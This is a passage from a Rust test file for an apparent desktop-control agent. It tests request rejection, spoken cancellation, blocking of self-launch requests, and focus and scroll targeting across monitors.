    assert_eq!(r.log.events("rejected")[0]["error"], "No matching action for request");
    r.c.command("Type a word").unwrap();
    r.c.command("/stop").unwrap();
    r.act("idle", None, &[]);
    assert_eq!(r.log.events("rejected").len(), 1);
}

#[test]
fn spoken_cancel_is_an_interruption_without_a_failure() {
    let mut r = Rig::new(true);
    r.act("close", None, &["kitty"]);
    r.act("cancel", None, &[]);
    let result = &r.log.events("omni_result")[0];
    assert_eq!(result["cancelled"], true);
    assert!(result["error"].is_null());
    assert!(r.log.events("rejected").is_empty());
    assert_eq!(r.log.events("activity").last().unwrap()["data"]["interrupted"], true);
}

#[test]
fn self_launch_requests_are_blocked_across_all_verbs() {
    let mut r = Rig::new(true);
    r.at([25, 65]);
    for request in [
        "Open Freedom Dive.",
        "Launch freedom-dive.desktop.",
        "Apri Freedom Dive!",
    ] {
        r.c.command(request).unwrap();
        r.act("click", Some("lower"), &["Brave browser icon in the taskbar"]);
    }
    assert_eq!(r.log.events("rejected").len(), 3);
    assert!(r.locator.calls.lock().unwrap().is_empty());
    assert!(r.log.events("drive").is_empty());
}

#[test]
fn focus_keeps_display_qualifier_and_scroll_accepts_window_content() {
    let mut r = Rig::new(true);
    r.c.desktop.state.visible_windows[0].app = "brave-browser".into();
    r.c.desktop.state.visible_windows[0].title = "Upper Brave".into();
    r.c.command("Focus the window on the upper monitor.").unwrap();
    r.act("focus", None, &["Brave"]);
    assert_eq!(r.log.events("drive").last().unwrap()["target"], "window 0xa");

    r.c.command("Focus the browser.").unwrap();
    r.act("focus", None, &["Brave"]);
    assert_eq!(r.log.events("rejected").len(), 1);

    r.c.command("Scroll down in the browser on the left.").unwrap();
    r.act("scroll", Some("lower"), &["browser content", "down"]);
    assert_eq!(r.log.events("drive").len(), 2);
    assert!(r.locator.calls.lock().unwrap().is_empty());
}
